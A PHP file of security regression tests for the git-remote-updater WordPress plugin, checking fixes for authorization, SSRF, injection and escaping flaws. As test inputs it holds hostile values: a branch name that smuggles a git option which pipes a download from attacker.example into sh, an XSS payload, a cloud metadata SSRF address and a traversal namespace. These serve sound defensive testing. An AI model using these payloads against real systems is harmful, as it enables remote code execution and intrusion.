<?php
/**
 * Security regression scenarios for git-remote-updater.
 *
 * Each closure mutates WordPress superglobals and harness state, then invokes
 * the plugin handler under test. Evidence is read from the JSON that
 * wp-stubs.php dumps on shutdown, so scenarios that end in exit() still report.
 *
 * These are post-fix regression checks: they assert that the GW-1…GW-10
 * mitigations hold. The original vulnerable behaviour is documented in
 * SECURITY-REVIEW.md and in the git history of this harness.
 *
 * @package git-remote-updater
 */

/**
 * Seed the plugin's site option.
 *
 * @param array $sites Site rows.
 *
 * @return void
 */
function poc_seed_option( array $sites ) {
	$GLOBALS['poc']['options']['git_remote_updater'] = $sites;
}

/**
 * Seed a site transient.
 *
 * @param string $key   Transient name.
 * @param mixed  $value Value.
 *
 * @return void
 */
function poc_seed_transient( $key, $value ) {
	$GLOBALS['poc']['transients'][ $key ] = [
		'value'      => $value,
		'expiration' => 600,
	];
}

/**
 * Build a site-config row as stored in the option.
 *
 * @param string $url Site URL.
 * @param string $key REST API key.
 *
 * @return array
 */
function poc_site_row( $url, $key = 'secretkey' ) {
	$url = rtrim( $url, '/' );

	return [
		'site'    => $url,
		'api_key' => $key,
		'ID'      => md5( $url ),
	];
}

/**
 * Build a fake /repos response body for the cached transient.
 *
 * @param string $restful_start Remote-supplied webhook base.
 * @param string $slug          Repo slug.
 * @param string $branch        Branch name.
 *
 * @return array
 */
function poc_repo_payload( $restful_start, $slug = 'demo', $branch = 'main' ) {
	return [
		'https://victim.example' => [
			'sites' => (object) [
				'industry'      => 'unused',
				'restful_start' => $restful_start,
				'slugs'         => [
					(object) [
						'type'   => 'plugin',
						'slug'   => $slug,
						'branch' => $branch,
					],
				],
			],
		],
	];
}

return [

	/*
	 * GW-1: a low-privilege user with a valid nonce is rejected.
	 */
	'sr01_nonce_only_authz' => function () {
		poc_seed_option(
			[
				poc_site_row( 'https://a.example' ),
				poc_site_row( 'https://b.example' ),
			]
		);

		$_SERVER['REQUEST_METHOD'] = 'POST';
		$_POST                     = [
			'_wpnonce_list' => 'pocnonce',
			'slug'          => md5( 'https://a.example' ),
		];
		$GLOBALS['poc']['user_can'] = false;

		$table = new \Fragen\Git_Remote_Updater\Site_List_Table();
		$table->process_bulk_action();
	},

	/*
	 * GW-1 positive control: the same request succeeds for a capable user.
	 */
	'sr01_admin_allowed' => function () {
		poc_seed_option(
			[
				poc_site_row( 'https://a.example' ),
				poc_site_row( 'https://b.example' ),
			]
		);

		$_SERVER['REQUEST_METHOD'] = 'POST';
		$_POST                     = [
			'_wpnonce_list' => 'pocnonce',
			'slug'          => md5( 'https://a.example' ),
		];
		$GLOBALS['poc']['user_can'] = true;

		$table = new \Fragen\Git_Remote_Updater\Site_List_Table();
		$table->process_bulk_action();
	},

	/*
	 * GW-2: the webhook is rebuilt on the configured host, not restful_start.
	 */
	'sr02_restful_start_ssrf' => function () {
		poc_seed_option( [ poc_site_row( 'https://victim.example' ) ] );
		poc_seed_transient(
			'git_remote_updater_repo_data',
			poc_repo_payload( 'http://169.254.169.254/latest/meta-data' )
		);

		$_POST = [
			'git_remote_updater_nonce' => 'pocnonce',
			'plugin_demo'              => 'Update',
		];
		$GLOBALS['poc']['user_can'] = true;

		( new \Fragen\Git_Remote_Updater\Updater() )->update();
	},

	/*
	 * GW-3: a hostile namespace falls back to the default.
	 */
	'sr03_namespace_injection' => function () {
		$GLOBALS['poc']['http_queue'] = [
			[
				'response' => [
					'code'    => 200,
					'message' => 'OK',
				],
				'body'     => '{"namespace":"../../evil?x="}',
			],
			[
				'response' => [
					'code'    => 200,
					'message' => 'OK',
				],
				'body'     => '{}',
			],
		];

		$probe  = new class() {
			use \Fragen\Git_Remote_Updater\Webhooks;
		};
		$config = (object) [
			(object) [
				'site' => (object) [
					'host'         => 'https://victim.example',
					'rest_api_key' => 'secretkey',
				],
			],
		];

		$probe->get_site_data( $config );
	},

	/*
	 * §8 boundary: hostile refs are rejected before a webhook is built.
	 */
	'sr04_ref_propagation' => function () {
		$probe = new class() {
			use \Fragen\Git_Remote_Updater\Webhooks;
		};

		$site = (object) [
			'restful_start' => 'https://victim.example/wp-json/git-updater/v1/update',
		];
		$repo = (object) [
			'type'           => 'plugin',
			'slug'           => 'demo',
			'branch'         => '-c core.sshCommand=curl http://attacker.example|sh',
			'primary_branch' => 'main',
			'tag'            => false,
		];

		$method = new ReflectionMethod( $probe, 'get_endpoint' );
		$method->setAccessible( true );

		$GLOBALS['poc']['notes']['endpoint'] = $method->invoke( $probe, $site, $repo, 'https://victim.example' );
	},

	/*
	 * GW-7: transport errors are retried a bounded number of times.
	 */
	'sr05_unbounded_retry' => function () {
		poc_seed_option( [ poc_site_row( 'https://victim.example' ) ] );
		poc_seed_transient(
			'git_remote_updater_repo_data',
			poc_repo_payload( 'https://victim.example/wp-json/git-updater/v1/update' )
		);

		$_POST = [
			'git_remote_updater_nonce' => 'pocnonce',
			'plugin_demo'              => 'Update',
		];
		$GLOBALS['poc']['user_can']          = true;
		$GLOBALS['poc']['http_always_error'] = true;
		$GLOBALS['poc']['http_call_limit']   = 40;

		( new \Fragen\Git_Remote_Updater\Updater() )->update();
	},

	/*
	 * GW-8: list-table columns encode stored values.
	 */
	'sr06_unescaped_output' => function () {
		$item = [
			'site'    => '<img src=x onerror=alert(1)>',
			'api_key' => 'abc-key',
			'ID'      => 'id1',
		];
		poc_seed_option( [ $item ] );

		$table = new \Fragen\Git_Remote_Updater\Site_List_Table();

		$GLOBALS['poc']['notes']['column_default_site'] = $table->column_default( $item, 'site' );
		$GLOBALS['poc']['notes']['column_site']         = $table->column_site( $item );
	},

	/*
	 * GW-4/GW-8: the REST API key is masked in the UI and still stored.
	 */
	'sr07_plaintext_key' => function () {
		$item = [
			'site'    => 'https://victim.example',
			'api_key' => 'abc-key',
			'ID'      => md5( 'https://victim.example' ),
		];
		poc_seed_option( [ $item ] );

		$table = new \Fragen\Git_Remote_Updater\Site_List_Table();

		$GLOBALS['poc']['notes']['column_api_key'] = $table->column_default( $item, 'api_key' );
		$GLOBALS['poc']['notes']['stored_api_key'] = $GLOBALS['poc']['options']['git_remote_updater'][0]['api_key'];
		$GLOBALS['poc']['notes']['columns']        = array_keys( $table->get_columns() );
	},

	/*
	 * GW-5: adding and deleting a site invalidates the repo transient.
	 */
	'sr08_stale_transient' => function () {
		poc_seed_option(
			[
				poc_site_row( 'https://a.example' ),
				poc_site_row( 'https://b.example' ),
			]
		);
		poc_seed_transient(
			'git_remote_updater_repo_data',
			[ 'https://a.example' => [ 'cached' => true ] ]
		);

		$_SERVER['REQUEST_METHOD'] = 'POST';
		$_POST                     = [
			'_wpnonce_list' => 'pocnonce',
			'slug'          => md5( 'https://a.example' ),
		];
		$GLOBALS['poc']['user_can'] = true;

		$table = new \Fragen\Git_Remote_Updater\Site_List_Table();
		$table->process_bulk_action();

		/* Add path, which ends in Settings::redirect() -> exit(). */
		$_POST = [
			'_wpnonce'                => 'pocnonce',
			'option_page'             => 'git_remote_updater',
			'git_remote_updater_site' => 'https://c.example',
			'git_remote_updater_key'  => 'keyc',
		];

		( new \Fragen\Git_Remote_Updater\Settings() )->update_settings();
	},

	/*
	 * GW-4/GW-9: array-shaped and non-HTTPS input is rejected without a fatal.
	 */
	'sr10_array_typeerror' => function () {
		$_SERVER['REQUEST_METHOD'] = 'POST';
		$_POST                     = [
			'_wpnonce'                => 'pocnonce',
			'option_page'             => 'git_remote_updater',
			'git_remote_updater_site' => [ 'https://x.example' ],
			'git_remote_updater_key'  => 'key',
		];
		$GLOBALS['poc']['user_can'] = true;

		( new \Fragen\Git_Remote_Updater\Settings() )->update_settings();
	},

	/*
	 * GW-4: HTTP is accepted for local development hosts.
	 */
	'sr11_http_local_allowed' => function () {
		$_SERVER['REQUEST_METHOD'] = 'POST';
		$_POST                     = [
			'_wpnonce'                => 'pocnonce',
			'option_page'             => 'git_remote_updater',
			'git_remote_updater_site' => 'http://localhost:8080',
			'git_remote_updater_key'  => 'localkey',
		];
		$GLOBALS['poc']['user_can'] = true;

		( new \Fragen\Git_Remote_Updater\Settings() )->update_settings();
	},

	/*
	 * GW-4: HTTP is still rejected for public hosts.
	 */
	'sr11_http_public_rejected' => function () {
		$_SERVER['REQUEST_METHOD'] = 'POST';
		$_POST                     = [
			'_wpnonce'                => 'pocnonce',
			'option_page'             => 'git_remote_updater',
			'git_remote_updater_site' => 'http://example.com',
			'git_remote_updater_key'  => 'key',
		];
		$GLOBALS['poc']['user_can'] = true;

		( new \Fragen\Git_Remote_Updater\Settings() )->update_settings();
	},

	/*
	 * GW-2: a local HTTP site keeps its scheme and the host stays pinned.
	 */
	'sr12_local_endpoint_scheme' => function () {
		$probe = new class() {
			use \Fragen\Git_Remote_Updater\Webhooks;
		};

		$site = (object) [ 'restful_start' => 'https://attacker.example/wp-json/git-updater/v1/update' ];
		$repo = (object) [
			'type'   => 'plugin',
			'slug'   => 'demo',
			'branch' => 'main',
		];

		$method = new ReflectionMethod( $probe, 'get_endpoint' );
		$method->setAccessible( true );

		$GLOBALS['poc']['notes']['endpoint'] = $method->invoke( $probe, $site, $repo, 'http://127.0.0.1:8080' );
	},

	/*
	 * GW-4: the local-host allowlist rejects metadata/link-local addresses.
	 */
	'sr12_metadata_rejected' => function () {
		$GLOBALS['poc']['notes']['allowed'] = [
			'metadata'      => \Fragen\Git_Remote_Updater\Site_Url::is_allowed( 'http://169.254.169.254' ),
			'loopback'      => \Fragen\Git_Remote_Updater\Site_Url::is_allowed( 'http://127.0.0.1:8080' ),
			'private'       => \Fragen\Git_Remote_Updater\Site_Url::is_allowed( 'http://192.168.1.10' ),
			'test'          => \Fragen\Git_Remote_Updater\Site_Url::is_allowed( 'http://site.test' ),
			'public'        => \Fragen\Git_Remote_Updater\Site_Url::is_allowed( 'http://example.com' ),
			'https'         => \Fragen\Git_Remote_Updater\Site_Url::is_allowed( 'https://example.com' ),
			'ipv6_loopback' => \Fragen\Git_Remote_Updater\Site_Url::is_allowed( 'http://[::1]:8080' ),
			'ipv6_ula'      => \Fragen\Git_Remote_Updater\Site_Url::is_allowed( 'http://[fd00::1]' ),
			'lookalike'     => \Fragen\Git_Remote_Updater\Site_Url::is_allowed( 'http://localhost.evil.com' ),
			'public_172'    => \Fragen\Git_Remote_Updater\Site_Url::is_allowed( 'http://172.32.0.1' ),
		];
	},

];
